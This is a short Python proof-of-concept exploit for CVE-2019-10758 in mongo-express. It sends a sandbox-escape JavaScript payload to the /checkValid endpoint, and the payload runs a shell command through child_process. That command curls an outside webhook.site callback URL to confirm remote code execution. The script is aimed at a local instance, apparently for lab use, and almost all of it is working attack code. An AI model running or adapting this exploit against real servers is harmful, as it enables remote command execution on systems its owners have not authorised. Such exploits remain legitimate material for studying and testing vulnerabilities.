import requests
import json


def mongo_shell(url):

   
    cmd = 'curl https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/mongo'

    # CVE-2019-10758: escape via constructor -> process -> child_process
    payload = (
        "this.constructor.constructor('return process')()"
        ".mainModule.require('child_process').execSync(" + json.dumps(cmd) + ")"
    )

    shell_url = f"{url}/checkValid"

    try:
        print(f"Sending POST request to {shell_url}...")
        shell_response = requests.post(
            shell_url,
            data={"document": payload},
        )
        print(f"HTTP {shell_response.status_code}")
        print(shell_response.text[:800])
    except requests.exceptions.RequestException as e:
        print(f"Exception occurred: {e}")
        print(f"Failed to connect to {url}.")
        return


mongo_shell('http://127.0.0.1:8081')
